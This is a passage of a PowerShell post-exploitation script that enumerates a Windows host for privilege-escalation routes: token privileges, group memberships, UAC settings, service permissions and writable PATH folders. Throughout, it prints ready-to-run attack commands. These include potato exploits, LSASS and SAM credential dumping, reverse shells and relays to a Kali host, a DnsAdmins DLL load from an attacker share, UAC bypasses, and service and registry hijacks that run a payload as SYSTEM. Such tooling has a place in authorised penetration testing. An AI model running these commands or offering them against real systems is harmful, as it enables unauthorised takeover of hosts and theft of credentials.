    if (@($script:Path) -notcontains "$($d.DeviceID)\") { $script:Path += "$($d.DeviceID)\" }
    Mid "another drive: $($d.DeviceID) $($d.VolumeName) ($([int]($d.Size / 1GB)) GB): sections 9 and 10 search its files too. Look at it by hand as well: dir /a $($d.DeviceID)\"
  }
}
$SHX = '^(ADMIN\$|IPC\$|[A-Z]\$|print\$|NETLOGON|SYSVOL)$'
$script:Shares = @(Wmi Win32_Share | Where-Object { $_.Name -notmatch $SHX })
if ($script:WmiOk -eq $false) {
  # each value of the Shares key is one share, its lines hold Path=<folder>
  # read as properties, not with a method call on the key: the same line works in ConstrainedLanguage
  $sk = Get-ItemProperty -LiteralPath 'HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Shares' -ErrorAction SilentlyContinue
  if ($sk) { foreach ($pr in @($sk.PSObject.Properties | Where-Object { 'PSPath', 'PSParentPath', 'PSChildName', 'PSDrive', 'PSProvider' -notcontains $_.Name -and $_.Name -notmatch $SHX })) { $pa = @($pr.Value) | Where-Object { $_ -match '^Path=' } | Select-Object -First 1; $script:Shares += New-Object PSObject -Property @{ Name = $pr.Name; Path = ("$pa" -replace '^Path=', '') } } }
}
foreach ($s in $script:Shares) { $w = CanWrite $s.Path; Mid "share $($s.Name) -> $($s.Path)$(if ($w) { "  (you can write the folder: $w)" })" }

Sec '1. Identity, privileges and groups'
Inf "$MyName  $MySid"
$dull = '^(Everyone|BUILTIN\\Users|NT AUTHORITY\\(INTERACTIVE|Authenticated Users|This Organization|NETWORK|BATCH|SERVICE|LOCAL|REMOTE INTERACTIVE LOGON|NTLM Authentication|Local account.*|Cloud Account Authentication|MICROSOFT ACCOUNT.*)|CONSOLE LOGON|LOCAL|Mandatory Label\\.*|.*\\None|.*\\Domain Users|Authentication authority asserted identity|MicrosoftAccount\\.*)$'
$named = @($script:Groups | Where-Object { $_ -notmatch $dull })
if ($named.Count) { Inf "groups: $($named -join ', ')" }

# token privileges. A privilege listed as Disabled is still yours: a tool turns it on when it uses it.
# An elevated admin or SYSTEM holds the abusable ones by default: no [VULN] line for them, they would only push the real next step down
function Priv($n) { -not $AdminFull -and $Privs.ContainsKey($n) }
if ($AdminFull) { Inf 'admin token: SeDebug, SeBackup, SeImpersonate and the other admin privileges come with it, no privilege exploit is needed'; Det "token privileges: $(($Privs.Keys | Sort-Object) -join ', ')" }
$spool = Get-Service Spooler
# where the service manager is closed, a running spoolsv.exe says the same
if (-not $spool -and (Get-Process spoolsv -ErrorAction SilentlyContinue)) { $spool = New-Object PSObject -Property @{ Status = 'Running' } }
if ((Priv 'SeImpersonatePrivilege') -or (Priv 'SeAssignPrimaryTokenPrivilege')) {
  $g = if ($script:Net4) { 'GodPotato-NET4.exe' } elseif ($script:Net35) { 'GodPotato-NET35.exe' } else { 'GodPotato-NET2.exe' }
  $o = @("$g -cmd `"cmd /c whoami`"", 'SigmaPotato.exe "whoami"')
  if ($spool -and "$($spool.Status)" -eq 'Running') { $o += 'PrintSpoofer64.exe -i -c cmd (the Spooler runs)' }
  if ($script:Build -gt 0 -and $script:Build -lt 17763) { $o += 'JuicyPotato.exe (build below 17763) with a CLSID for this OS' } else { $o += 'JuicyPotatoNG.exe, SweetPotato.exe, SharpEfsPotato.exe, PrintNotifyPotato.exe' }
  $o += 'RoguePotato.exe -r <kali> -e "cmd /c whoami" -l 9999 (on Kali: sudo socat tcp-listen:135,reuseaddr,fork tcp:<this host>:9999)'
  if ($script:Net4) { $o += "EfsPotato.cs from ~/Tools: $WIN\Microsoft.NET\Framework64\v4.0.30319\csc.exe EfsPotato.cs -nowarn:1691,618, then EfsPotato.exe whoami" }
  $wrm = Get-Service WinRM
  if ($wrm -and "$($wrm.Status)" -ne 'Running') { $o += 'RogueWinRM.exe -p C:\Windows\System32\cmd.exe (the WinRM service is stopped)' }
  Hi 'SeImpersonate' "SeImpersonate or SeAssignPrimaryToken: SYSTEM with a potato. $($o -join '  |  ')"
} elseif ($MySid -match '^S-1-5-(19|20)$' -or $MySid -like 'S-1-5-80-*' -or $MySid -like 'S-1-5-82-*' -or $MyName -match '(?i)^(iis apppool|nt service)\\') {
  Hi 'FullPowers' 'service account without SeImpersonate: FullPowers.exe gives the stripped privileges back, then a potato'
}
if (Priv 'SeBackupPrivilege') { Hi 'SeBackupPrivilege' "SeBackupPrivilege: reg save hklm\sam sam.hiv; reg save hklm\system system.hiv; then secretsdump LOCAL. On a DC: diskshadow copy of ntds.dit, robocopy /b" }
if (Priv 'SeRestorePrivilege') { Hi 'SeRestorePrivilege' 'SeRestorePrivilege: write any file (SeRestoreAbuse.exe, or replace Utilman.exe and trigger it at the logon screen)' }
if (Priv 'SeDebugPrivilege') { Hi 'SeDebugPrivilege' 'SeDebugPrivilege: read LSASS (procdump64.exe -ma lsass.exe) or take the token of a SYSTEM process. A command as SYSTEM with no dump: ipmo .\psgetsys.ps1; ImpersonateFromParentPid -ppid (Get-Process winlogon).Id -command C:\Windows\System32\cmd.exe -cmdargs "/c <command>"' }
if (Priv 'SeTakeOwnershipPrivilege') { Hi 'SeTakeOwnershipPrivilege' 'SeTakeOwnershipPrivilege: takeown /f <file>; icacls <file> /grant <you>:F (a service binary, Utilman.exe, a protected file). An auto-start SYSTEM service such as the Print Spooler (spoolsv.exe): take the file and its folder, move the original aside, put your program under its name, then restart the service or reboot' }
if (Priv 'SeLoadDriverPrivilege') { Hi 'SeLoadDriverPrivilege' 'SeLoadDriverPrivilege: load a vulnerable driver (EoPLoadDriver.exe with Capcom.sys)' }
if (Priv 'SeManageVolumePrivilege') { Hi 'SeManageVolumePrivilege' 'SeManageVolumePrivilege: SeManageVolumeExploit.exe makes C:\ writable for Users, then plant a DLL (tzres.dll for systeminfo, Printconfig.dll)' }
if (Priv 'SeTcbPrivilege') { Hi 'SeTcbPrivilege' 'SeTcbPrivilege: act as the system (TcbElevation.exe)' }
if (Priv 'SeCreateTokenPrivilege') { Hi 'SeCreateTokenPrivilege' 'SeCreateTokenPrivilege: build a token with the Administrators group' }
if (Priv 'SeRelabelPrivilege') { Mid 'SeRelabelPrivilege: lower the integrity label of a protected object and take it over' }
if ((Priv 'SeMachineAccountPrivilege') -and $script:Domain) { Inf 'SeMachineAccountPrivilege: you may add computer accounts (RBCD and Kerberos relay need that)' }
$script:CanReboot = $Privs.ContainsKey('SeShutdownPrivilege')

# groups that are a route
$G = @(
  @('S-1-5-32-551$', 'Backup Operators: save the SAM and SYSTEM hives (reg save, or nxc smb -M backup_operator against a DC)', 1),
  @('S-1-5-32-549$', 'Server Operators: sc config <service> binPath= "<your command>", then stop and start it', 1),
  @('S-1-5-32-548$', 'Account Operators: create users and change non-protected groups (add yourself to a group with rights)', 1),
  @('S-1-5-32-550$', 'Print Operators: SeLoadDriver in an elevated shell, load a vulnerable driver', 1),
  @('S-1-5-32-578$', 'Hyper-V Administrators: read the virtual disk of a guest (a DC), or the hard link route to SYSTEM', 1),
  @('(?i)\\DnsAdmins$', 'DnsAdmins: dnscmd <dc> /config /serverlevelplugindll \\<kali>\share\x.dll, then restart DNS', 1),
  @('-512$|-519$|-518$', 'Domain Admins, Enterprise Admins or Schema Admins: the domain is yours (secretsdump)', 1),
  @('-520$', 'Group Policy Creator Owners: create a GPO; with a link right it runs commands (SharpGPOAbuse.exe)', 0),
  @('(?i)Azure Admins|ADSyncAdmins', 'Azure AD Connect admins: read the sync account password (azuread_decrypt_msol.ps1)', 1),
  @('(?i)WSUS Administrators', 'WSUS Administrators: push an update that runs a command (SharpWSUS)', 1),
  @('(?i)Exchange (Windows|Trusted)|Organization Management', 'Exchange group: WriteDacl on the domain, grant yourself DCSync', 1),
  @('(?i)LAPS', 'a LAPS group: read the local admin passwords (nxc ldap -M laps)', 0),
  @('S-1-5-32-573$', 'Event Log Readers: read the Security and PowerShell logs for passwords in command lines', 0),
  @('S-1-5-32-555$', 'Remote Desktop Users: RDP works for this account', 0),
  @('S-1-5-32-580$', 'Remote Management Users: WinRM works for this account (evil-winrm)', 0),
  @('S-1-5-32-562$', 'Distributed COM Users: DCOM activation, a potato trigger from another session', 0),
  @('(?i)docker-users', 'docker-users: docker run -v c:\:c:\host mounts the disk', 1)
)
foreach ($r in $G) { if (HasGroup $r[0]) { if ($r[2]) { Hi (($r[1] -split ':')[0]) "group $($r[1])" } else { Mid "group $($r[1])" } } }

# other accounts
function NetGroup($g) { $o = @(net localgroup $g 2>$null); $i = 0; $m = @(); foreach ($l in $o) { if ($l -match '^-{5}') { $i = 1; continue }; if ($i -and $l -and $l -notmatch '^The command') { $m += $l.Trim() } }; $m }
$adm = @(NetGroup 'Administrators'); if ($adm.Count) { Inf "Administrators: $($adm -join ', ')" }
# a domain account or group in the local Administrators: its password or hash is admin on this host. The two default groups say nothing new
if ($script:Domain -and -not $script:IsDC) {
  $dadm = @($adm | Where-Object { $_ -match '^[^\\]+\\.+' -and $_ -notmatch ('(?i)^(NT AUTHORITY|BUILTIN|' + [regex]::Escape($env:COMPUTERNAME) + ')\\') -and $_ -notmatch '(?i)\\(Domain Admins|Enterprise Admins)$' })
  if ($dadm.Count) { Mid "domain accounts in the local Administrators of this host: $($dadm -join ', '). A password or hash of one of them (or of a member, for a group) is admin here: nxc smb <this host> -u <user> -p <pass> shows Pwn3d!" }
}
foreach ($g in 'Remote Desktop Users', 'Remote Management Users', 'Backup Operators') { $m = @(NetGroup $g); if ($m.Count) { Inf "${g}: $($m -join ', ')" } }
$lu = @(Wmi Win32_UserAccount 'LocalAccount=True' | ForEach-Object { "$($_.Name)$(if ($_.Disabled) { ' (off)' })" })
# net user: the names stand in columns below the dashed line; the closing message is the one line that ends with a full stop
if (-not $lu.Count) { $i = 0; foreach ($l in @(net user 2>$null)) { if ($l -match '^-{5}') { $i = 1; continue }; if ($i -and $l.Trim() -and $l -notmatch '\.\s*$') { $lu += @($l.Trim() -split '\s{2,}' | Where-Object { $_ }) } } }
if ($lu.Count) { Inf "local users: $($lu -join ', ')" }
foreach ($h in @(Get-ChildItem "$SD\Users" -Force | Where-Object { $_.PSIsContainer -and $_.Name -notmatch '^(Public|Default|Default User|All Users|defaultuser\d*)$' -and $_.FullName -ne $env:USERPROFILE })) {
  $e = $null; $c = @(Get-ChildItem -LiteralPath $h.FullName -Force -ErrorVariable e -ErrorAction SilentlyContinue)
  if ($c.Count -gt 0 -and -not $AdminFull) { Mid "you can read the home folder $($h.FullName)" } else { Det "home folder: $($h.FullName)$(if (-not $c.Count) { ' (no access)' })" }
  # a home or Desktop folder you may change: grant yourself the files in it
  if (-not $AdminFull) { foreach ($d in $h.FullName, "$($h.FullName)\Desktop") { $w = AclWrite $d; if ($w) { Hi 'Writable user folder' "you can change the folder $d of another user ($w): icacls `"$d\*`" /grant `"${MyName}:F`" /t gives you its files" } } }
}
$q = @(qwinsta 2>$null | Where-Object { $_ -notmatch '^>' -and $_ -match '^\s*(?:\S+\s+)?(\S+)\s+\d+\s+(Active|Disc)' -and $matches[1] -notmatch '(?i)^(services|console|rdp-tcp(#\d+)?)$' -and $matches[1] -ne $env:USERNAME })
if ($q.Count) { Mid 'another user has a session here (a logged-on admin: token theft with SeImpersonate, or tscon as SYSTEM):'; Ind (Cap $q 6) }
# every logon session of this host (klist sessions, an admin sees them all): LSASS keeps the hash, ticket or password of each until the logoff
$script:SessA = @()
if ($AdminFull) {
  $script:SessA = @(SessAccts @(klist.exe sessions 2>$null) | Where-Object { $_ -notmatch ('(?i)^' + [regex]::Escape($MyName) + ' ') })
  if ($script:SessA.Count) { Mid "logon sessions of other accounts on this host: $((Cap $script:SessA 12) -join ', '). LSASS holds their credentials while the session lasts (the script does not dump it): procdump64.exe -accepteula -ma lsass.exe lsass.dmp, then on Kali pypykatz lsa minidump lsass.dmp" }
}
$na = @(net accounts 2>$null | Where-Object { $_ -match 'Lockout threshold|Minimum password length' }); if ($na.Count) { Inf "password policy: $(($na | ForEach-Object { ($_ -replace '\s{2,}', ' ').Trim() }) -join '; ')" }

Sec '2. UAC'
$pol = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System'
$lua = Reg $pol 'EnableLUA'; $cpa = Reg $pol 'ConsentPromptBehaviorAdmin'; $latfp = Reg $pol 'LocalAccountTokenFilterPolicy'
Det "EnableLUA $lua, ConsentPromptBehaviorAdmin $cpa, LocalAccountTokenFilterPolicy $latfp, FilterAdministratorToken $(Reg $pol 'FilterAdministratorToken')"
if ($AdminFull) { Inf 'this shell is elevated (admin). SYSTEM: PsExec64.exe -accepteula -s -i cmd, or sc create with a binPath. Then loot: SAM, LSA secrets, LSASS, DPAPI' }
elseif ($AdminSplit) {
  if ($cpa -eq 0) { Hi 'UAC bypass' 'you are in Administrators behind UAC and UAC does not prompt: Start-Process cmd -Verb RunAs gives the full token' }
  elseif ($cpa -eq 2) { Hi 'UAC bypass' 'you are in Administrators behind UAC set to always notify: a GUI session is needed (RDP, click Yes), or RunasCs.exe <user> <pass> cmd.exe -r <kali>:<port> -l 8 --bypass-uac with the password' }
  else { Hi 'UAC bypass' 'you are in Administrators behind UAC: bypass it for the full token (FodhelperBypass.ps1, or RunasCs.exe <user> <pass> cmd.exe -r <kali>:<port> -l 8 --bypass-uac with the password)' }
}
if ($latfp -eq 1) { Inf 'LocalAccountTokenFilterPolicy 1: a local admin account gets a full token over the network (psexec, wmiexec with the local account)' }
# Admin Protection (Windows 11 24H2 and later): the admin token lives in a separate shadow account; UIAccess programs started through AppInfo are the known way around it
if ((Reg $pol 'TypeOfAdminApprovalMode') -eq 2) { Inf "Admin Protection is on$(if ($AdminSplit) { ' and you are an admin behind it' }): UIAccess bypasses through AppInfo secure-path checks (HackTricks: uiaccess-admin-protection-bypass) reach high integrity without a prompt" }
# RegPwn / ATConfig (CVE-2026-24291): SYSTEM copies the accessibility settings of this desktop session from an HKLM key the user may write; a registry
# link there turns that copy into a write of any HKLM value (a service ImagePath). It needs a desktop session (the copy runs on the secure desktop)
if (-not $AdminFull -and $script:Sess -ne 0) {
  $atk = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session$($script:Sess)\ATConfig"
  if (Test-Path -LiteralPath $atk) { $w = AclWrite $atk; if ($w) { Mid "you can write $atk ($w): RegPwn (CVE-2026-24291) races the SYSTEM copy of the accessibility settings into any HKLM value; check that the 2026 update for it is missing" } }
}

Sec '3. Services'
# the trustee names of a service SDDL that are in my token
$AL = @{ 'S-1-1-0' = 'WD'; 'S-1-5-11' = 'AU'; 'S-1-5-32-545' = 'BU'; 'S-1-5-4' = 'IU'; 'S-1-5-6' = 'SU'; 'S-1-5-2' = 'NU'; 'S-1-5-32-544' = 'BA'
  'S-1-5-32-547' = 'PU'; 'S-1-5-32-555' = 'RD'; 'S-1-5-32-551' = 'BO'; 'S-1-5-32-549' = 'SO'; 'S-1-5-32-548' = 'AO'; 'S-1-5-32-550' = 'PO'
  'S-1-5-18' = 'SY'; 'S-1-5-19' = 'LS'; 'S-1-5-20' = 'NS'; 'S-1-5-7' = 'AN'; 'S-1-5-32-546' = 'BG'; 'S-1-5-32-580' = 'RM'; 'S-1-5-32-573' = 'ER' }
$mysd = @{}
foreach ($s in $script:Sids) {
  $mysd[$s] = 1; if ($AL.ContainsKey($s)) { $mysd[$AL[$s]] = 1 }
  if ($s -match '^S-1-5-21-.*-513$') { $mysd['DU'] = 1 }; if ($s -match '^S-1-5-21-.*-512$') { $mysd['DA'] = 1 }; if ($s -match '^S-1-5-21-.*-515$') { $mysd['DC'] = 1 }
}
function SvcRights($sddl) {
  $r = @{}
  foreach ($m in [regex]::Matches("$sddl", '\(A;[^;]*;([A-Za-z0-9]*);[^;]*;[^;]*;([^)]+)\)')) {
    $t = $m.Groups[2].Value; if (-not $mysd.ContainsKey($t)) { continue }
    $x = $m.Groups[1].Value
    if ($x -match '^0x') {
      $v = [int]$x
      if ($v -band (2 -bor 0x40000 -bor 0x80000 -bor 0x10000000 -bor 0x40000000)) { $r['DC'] = $t }; if ($v -band 0x10) { $r['RP'] = $t }; if ($v -band 0x20) { $r['WP'] = $t }
    } else { for ($i = 0; $i + 1 -lt $x.Length; $i += 2) { $r[$x.Substring($i, 2)] = $t } }
  }
  $r
}
# the permissions of one service, read with sc.exe sdshow. A WinRM logon may not list the services but may still read each one:
# so every service is asked, and only "FAILED 5" (access denied, the same text in every display language) counts as a refusal
$script:SdOk = 0; $script:SdNo = 0
function SvcSd($n) {
  $o = (sc.exe sdshow $n 2>&1) -join ''
  if ($o -match 'FAILED 5\b') { $script:SdNo++; return @{} }
  if ($o -match '^\s*D:') { $script:SdOk++ }
  SvcRights $o
}
$scok = $true
# the service manager itself: a token that may create a service (DC here = SC_MANAGER_CREATE_SERVICE, KA = all) starts any program as SYSTEM
if (-not $AdminFull) {
  $scm = SvcRights ((sc.exe sdshow scmanager 2>&1) -join '')
  $ch = $null; foreach ($k in 'DC', 'KA', 'WD', 'WO', 'GA', 'GW') { if ($scm.ContainsKey($k)) { $ch = "$k for $($scm[$k])"; break } }
  if ($ch) { Hi 'Service Control Manager DACL' "the service manager lets your token create a service ($ch), and a new service may run as LocalSystem. sc.exe create <name> binPath= `"cmd /c <command>`" obj= LocalSystem start= auto, then a reboot runs it. sc.exe start is refused for a plain user (a new service gives its maker no start right through sc.exe); only the handle that created the service starts it at once: CreateService, then StartService on that handle, in one PowerShell call (lab-run on Server 2012 R2)" }
}
# what starts a service that you cannot start yourself, from its TriggerInfo key (the trigger types of SERVICE_TRIGGER)
function TrigHow($n) {
  $out = @()
  foreach ($t in @(Get-ChildItem "HKLM:\SYSTEM\CurrentControlSet\Services\$n\TriggerInfo" -ErrorAction SilentlyContinue)) {
    $p = Get-ItemProperty -LiteralPath $t.PSPath; if ($p.Action -ne 1) { continue }
    $d = $p.Data0; if ($d -is [byte[]]) { $d = [Text.Encoding]::Unicode.GetString($d).TrimEnd([char]0) }
    $g = ''; if ($p.GUID -is [byte[]] -and $p.GUID.Length -eq 16) { $g = "$(New-Object Guid (, [byte[]]$p.GUID))".ToLower() }
    $out += switch ([int]$p.Type) {
      6 { if ($g -eq '1f81d131-3fac-4537-9e0c-7e7b0c2f4b55') { "a client that opens the pipe \\.\pipe\$d starts it: `$p = New-Object System.IO.Pipes.NamedPipeClientStream('.', '$d', 'InOut'); try { `$p.Connect(1000) } catch { }" } else { "an Endpoint Mapper lookup of the RPC interface $d starts it" } }
      5 { 'a Group Policy trigger: gpupdate /force starts it when that policy type exists' }
      2 { 'it starts when the host gets an IP address (boot, or an adapter going down and up)' }
      20 { "an event of the ETW provider $g starts it (code that writes to that provider)" }
      1 { "a device of interface class $g starts it (needs a device)" }
      3 { 'its domain join state is checked at boot' }
      4 { 'a firewall rule change can start it (admin)' }
      7 { 'a WNF state change starts it' }
      default { "trigger type $($p.Type)" }
    }
  }
  $out
}
$nsvc = 0; $script:Svc3 = @(); $script:SvcExe = @{}; $tps = @(); $script:SvcAcct = @()
foreach ($s in @(Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Services\*' | Where-Object { $_.ImagePath -and ($_.Type -band 0x30) })) {
  $n = $s.PSChildName; $img = "$($s.ImagePath)"; $acct = "$($s.ObjectName)"; $nsvc++
  $script:Svc3 += $n; $se = ExeOf $img; if ($se) { $script:SvcExe[$se.ToLower()] = 1 }
  if ($img -notmatch '(?i)^"?(\\SystemRoot|%SystemRoot%|%windir%|[a-z]:\\windows|system32|\\\?\?\\[a-z]:\\windows)\\') { $tps += "$n  (start $($s.Start), as $(if ($acct) { $acct } else { 'LocalSystem' }))  $(Cut $img 120)" }
  $lab = "service $n (runs as $(if ($acct) { $acct } else { 'LocalSystem' }), start $($s.Start))"
  $before = $script:HI.Count
  $rr = @{}
  if ($scok) {
    $rr = SvcSd $n
    $ch = $null; foreach ($k in 'DC', 'WD', 'WO', 'GA', 'GW') { if ($rr.ContainsKey($k)) { $ch = "$k for $($rr[$k])"; break } }
    # a disabled service (start 4) must be switched on in the same command
    if ($ch -and -not $AdminFull) { Hi 'Weak service DACL' "${lab}: your token may change its configuration ($ch): sc.exe config $n binPath= `"cmd /c <command>`" obj= LocalSystem$(if ($s.Start -eq 4) { ' start= demand' })" }
  }
  if (-not $AdminFull) {
    $w = AclWrite "HKLM:\SYSTEM\CurrentControlSet\Services\$n"
    if ($w) { Hi 'Writable service registry key' "${lab}: you can write its registry key ($w): reg add HKLM\SYSTEM\CurrentControlSet\Services\$n /v ImagePath /t REG_EXPAND_SZ /d <program> /f (note the old value first: reg query. Error 1053 at the next start is normal, your program has run)" }
    Unquoted $img $lab
    Pin $img $lab 1
    if ($s.FailureCommand) { Pin "$($s.FailureCommand)" "$lab, recovery command" 1 }
    $pd = Reg "HKLM:\SYSTEM\CurrentControlSet\Services\$n\Parameters" 'ServiceDll'; if ($pd -and "$pd" -notmatch '(?i)^(%SystemRoot%|[a-z]:\\windows)\\') { Pin "$pd" "$lab, ServiceDll" 1 }
    # a subkey you can write while the key itself is closed to you: Parameters names the DLL of a svchost service (ServiceDll) and the program of a service wrapper (NSSM: Application)
    if (-not $w) {
      foreach ($sk in @(Get-ChildItem -LiteralPath "HKLM:\SYSTEM\CurrentControlSet\Services\$n" -ErrorAction SilentlyContinue)) {
        $skn = $sk.PSChildName; $skw = AclWrite "HKLM:\SYSTEM\CurrentControlSet\Services\$n\$skn"; if (-not $skw) { continue }
        $skp = Get-ItemProperty -LiteralPath $sk.PSPath
        if ($skp.ServiceDll) { Hi 'Writable service Parameters key' "${lab}: you can write its subkey $skn ($skw), which names the DLL the service loads (ServiceDll $($skp.ServiceDll)): reg add HKLM\SYSTEM\CurrentControlSet\Services\$n\$skn /v ServiceDll /t REG_EXPAND_SZ /d <your dll> /f (note the old value first: reg query), it loads at the next start of the service" }
        elseif ($skp.Application) { Hi 'Writable service Parameters key' "${lab}: you can write its subkey $skn ($skw), which names the program the service wrapper starts (Application $($skp.Application)): reg add HKLM\SYSTEM\CurrentControlSet\Services\$n\$skn /v Application /d <program> /f (note the old value first: reg query), it runs at the next start of the service" }
        else { Mid "${lab}: you can write its subkey $skn ($skw): the values there steer the service. Read them (reg query HKLM\SYSTEM\CurrentControlSet\Services\$n\$skn /s) and look for a path, a DLL or a command" }
      }
    }
  }
  # a service wrapper (NSSM, srvany) keeps the real program and its arguments under Parameters, and a service may carry its own environment
  $pk = Get-ItemProperty -LiteralPath "HKLM:\SYSTEM\CurrentControlSet\Services\$n\Parameters" -ErrorAction SilentlyContinue
  $pv = @(); if ($pk) { foreach ($vn in 'Application', 'AppParameters', 'AppEnvironment', 'AppEnvironmentExtra') { if ($pk.$vn) { $pv += "${vn}=$(@($pk.$vn) -join ' ')" } } }
  foreach ($e in @($s.Environment)) { if ($e) { $pv += "Environment: $e" } }
  foreach ($v in $pv) { if ($v -match $ARGSECRX -or $v -match '(?i)(pass|pwd|secret|token|api_?key)\w*=\S') { Mid "service $n keeps what looks like a password in its registry parameters: $(Cut $v 160)" } }
  if ($pk -and $pk.Application -and -not $AdminFull) { Pin "`"$($pk.Application)`" $($pk.AppParameters)" "$lab, the program its wrapper starts" 1 }
  if ($script:HI.Count -gt $before) {
    if ($rr.ContainsKey('RP') -and $rr.ContainsKey('WP')) { Inf "  you may stop and start $n yourself: sc.exe stop $n; sc.exe start $n" }
    elseif ($rr.ContainsKey('RP')) { Inf "  you may start ${n}: sc.exe start $n" }
    elseif ($s.Start -eq 2) { Inf "  $n starts at boot$(if ($script:CanReboot) { ': shutdown /r /t 0 works for you (SeShutdownPrivilege)' } else { ': it needs a reboot or a crash of the service' })" }
    else {
      $tg = @(TrigHow $n)
      if ($tg.Count) { Inf "  you cannot start $n yourself, but a trigger does: $($tg -join '; ')" }
      elseif ($s.Start -eq 4) { Inf "  $n is disabled and you cannot start it: it runs only after an admin or a reboot starts it" }
      else { Inf "  $n is not started at boot, has no trigger and you cannot start it: wait for whatever starts it (another service, a task, an admin)" }
    }
  }
  if ($acct -and $acct -notmatch '(?i)^(LocalSystem|NT AUTHORITY\\|NT SERVICE\\|\.\\?$)' -and $acct -notmatch '(?i)^(Local|Network)\s?Service$') {
    $script:SvcAcct += $acct
    Mid "service $n runs as the account $acct ($(Cut $img 90)): its password sits in the LSA secrets (admin needed), and the account may open other hosts"
  }
  if ($img -notmatch '(?i)\\svchost\.exe' -and $img -match '(?i)(\s--?p(ass(word)?)?[ =:]\s*[^-\s/]\S{2,}|password[=:]\S|pwd[=:]\S|/pass(word)?[=:]\S)') { Mid "service $n has what looks like a password in its command line: $(Cut $img 160)" }
}
Det "$nsvc services read. A [VULN] line above = something you can change. No such line = you can change nothing in them"
if ($script:SdNo -and -not $script:SdOk) { NotRead 'the permissions of the services (sc.exe sdshow is refused for all of them): a service you may reconfigure is not seen' 'run again from an interactive logon (RunasCs.exe <user> <pass> powershell.exe -r <kali>:<port> -l 2), or try sc.exe sdshow <name> for one service by hand' }
elseif ($script:SdNo) { Det "sc.exe sdshow was refused for $script:SdNo services (read for $script:SdOk)" }
# every service key, drivers too: a key where your token may create a subkey (KEY_CREATE_SUB_KEY, bit 4) is enough without the right to set a value.
# A Performance subkey with Library, Open, Collect and Close makes a performance consumer load your DLL; a WMI query on the Win32_Perf classes is one that runs as SYSTEM
if (-not $AdminFull) {
  # ConstrainedLanguage: the provider and Get-Acl read the same keys and rules
  $svk = $null
  if ($Full) { $svk = [Microsoft.Win32.Registry]::LocalMachine.OpenSubKey('SYSTEM\CurrentControlSet\Services'); $svn = @($svk.GetSubKeyNames()) }
  else { $svn = @(Get-ChildItem -LiteralPath 'HKLM:\SYSTEM\CurrentControlSet\Services' -ErrorAction SilentlyContinue | ForEach-Object { $_.PSChildName }) }
  foreach ($n in $svn) {
    $acl = $null; $rules = @()
    if ($Full) { try { $k = $svk.OpenSubKey($n); if ($k) { $acl = $k.GetAccessControl(); $k.Close() } } catch { $acl = $null }; if ($acl) { $rules = @($acl.GetAccessRules($true, $true, [Security.Principal.NTAccount])) } }
    else { $acl = Get-Acl -Path (Esc "HKLM:\SYSTEM\CurrentControlSet\Services\$n") -ErrorAction SilentlyContinue; if ($acl) { $rules = @($acl.Access) } }
    if (-not $acl) { continue }
    $subw = $null; $fullw = $null
    foreach ($a in $rules) {
      if ("$($a.AccessControlType)" -ne 'Allow' -or (([int]$a.PropagationFlags) -band 2) -or -not $script:Me.ContainsKey("$($a.IdentityReference)".ToLower())) { continue }
      $r = [int]$a.RegistryRights
      if ($r -band $WMASK) { $fullw = "$($a.IdentityReference)" } elseif ($r -band 4) { $subw = "$($a.IdentityReference)" }
    }
    # a full write on a service of section 3 is reported there; here only the keys that loop does not read (drivers, keys without a program)
    if ($fullw -and $script:Svc3 -notcontains $n) { Mid "you can write the registry key of $n ($fullw): its ImagePath decides what starts (a driver needs a signed file)" }
    elseif ($subw -and -not $fullw -and -not (Test-Path "HKLM:\SYSTEM\CurrentControlSet\Services\$n\Performance")) {
      Hi 'Service Performance key' "service ${n}: your token may create a subkey in its registry key ($subw): reg add HKLM\SYSTEM\CurrentControlSet\Services\$n\Performance /v Library /d <your dll>, plus the values Open=OpenPerfData, Collect=CollectPerfData, Close=ClosePerfData (the DLL exports those three); then Get-WmiObject -List | Where-Object { `$_.Name -like 'Win32_Perf*' } makes WMI load it as SYSTEM"
    }
  }
}
if ($tps.Count) {
  $sn = @($tps | ForEach-Object { $_ -replace '\s+\(start .*$', '' })
  Inf "$($tps.Count) services run a program outside ${WIN}: $((Cap $sn 14) -join ', ')"
  Det "services that run a program outside $WIN (start: 2 boot, 3 manual, 4 off):"; DInd $tps
}

Sec '4. DLL search path and system folders'
if (-not $AdminFull) {
  $mp = "$(Reg 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Environment' 'Path')"
  $wp = @(); $pdirs = @(); $firstW = -1
  foreach ($d in @($mp.Split(';') | Where-Object { $_ })) {
    $d = (Expand $d).TrimEnd('\'); if (-not $d) { continue }
    $pdirs += $d
    $w = CanWrite $d
    if ($w) { $wp += "$d ($w)"; if ($firstW -lt 0) { $firstW = $pdirs.Count - 1 } }
  }
  if ($wp.Count) {
    Hi 'Writable PATH folder' "you can write $($wp.Count) folder$(if ($wp.Count -gt 1) { 's' }) of the system PATH: $($wp -join '; ')"
    # a KnownDLL is mapped from \KnownDlls and never searched. A PATH folder before the writable one that holds the name wins too
    # read as properties, not with a method call on the key: the same line works in ConstrainedLanguage
    $kd = @{}; $kk = Get-ItemProperty -LiteralPath 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs' -ErrorAction SilentlyContinue
    if ($kk) { foreach ($pr in @($kk.PSObject.Properties | Where-Object { 'PSPath', 'PSParentPath', 'PSChildName', 'PSDrive', 'PSProvider' -notcontains $_.Name })) { $kd["$($pr.Value)".ToLower()] = 1 } }
    $early = @(); if ($firstW -gt 0) { $early = @($pdirs[0..($firstW - 1)]) }
    $ed = if ($script:IsServer) { 'Server' } else { 'Client' }
    $ph = @(); $ph2 = @(); $phx = @(); $present = @()
    foreach ($r in $PhantomDll) {
      $a = $r.Split('|'); $k = "HKLM:\SYSTEM\CurrentControlSet\Services\$($a[1])"
      $st = Reg $k 'Start'
      if ($kd.ContainsKey($a[0].ToLower())) { $present += "$($a[0]) is a KnownDLL: never searched"; continue }
      $where = $null
      foreach ($d in @("$WIN\System32", "$WIN\SysNative", "$WIN\SysWOW64", "$WIN\System", $WIN) + $early) { if (Test-Path -LiteralPath "$d\$($a[0])") { $where = $d; break } }
      if ($where) { $present += "$($a[0]) already in $where"; continue }
      if ($st -eq $null -or "$st" -eq '4') { continue }
      $inr = ($script:Build -ge [int]$a[2] -and ($a[3] -eq '0' -or $script:Build -le [int]$a[3]))
